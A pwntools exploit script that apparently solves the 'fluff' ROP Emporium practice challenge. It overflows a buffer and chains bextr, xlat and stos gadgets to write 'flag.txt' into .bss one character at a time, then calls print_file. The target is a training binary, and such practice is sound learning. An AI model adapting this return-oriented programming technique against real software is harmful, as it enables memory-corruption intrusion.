from pwn import *

exe = './fluff'
elf = context.binary = ELF(exe)
context.log_level = 'debug'

xlat = 0x400628     # xlat   BYTE PTR [rbx]; ret
bextr = 0x40062a    # pop rdx; pop rcx; add rcx,0x3ef2; bextr  rbx,rcx,rdx; ret
stos = 0x400639     # stos   BYTE PTR [rdi],al; ret
mov_eax = 0x400610  # mov eax, 0 ; pop rbp ; ret
pop_rdi = 0x4006a3
bss = 0x601048
print_file = 0x400510

# useful string
# fluff           0x6003c4 'fluff.so'
# fluff           0x6003c1 'libfluff.so'
# fluff           0x40040c 'art_main'
# fluff           0x6003cf 'gmon_start__'
# fluff           0x6003c9 0x6d675f5f006f732e /* '.so' */
# fluff           0x60040b 'tart_main'
# fluff           0x600248 'x86-64.so.2'
# Note: Focus only binary address because libc address was unpredicable because of ASLR
# Note: We don't have any gadget to set rax/eax/al 

table_addr = [0x6003c4, 0x6003c1, 0x40040c, 0x6003cf, 0x6003c9, 0x60040b, 0x600248, 0x60040b] # 'flag.txt'
def write_char(addr):
    data = flat(
        bextr,
        0x2000,
        addr-0x3ef2,
        
        mov_eax,
        0x0,
        xlat,
        stos
    )
    return data
    
p = process()

payload = b'A' * 40 + p64(pop_rdi) + p64(bss)

for addr in table_addr:
    payload += write_char(addr)

payload += flat(
    # print flag
    pop_rdi,
    bss,
    print_file
)
p.sendafter(b'> ', payload)
p.interactive()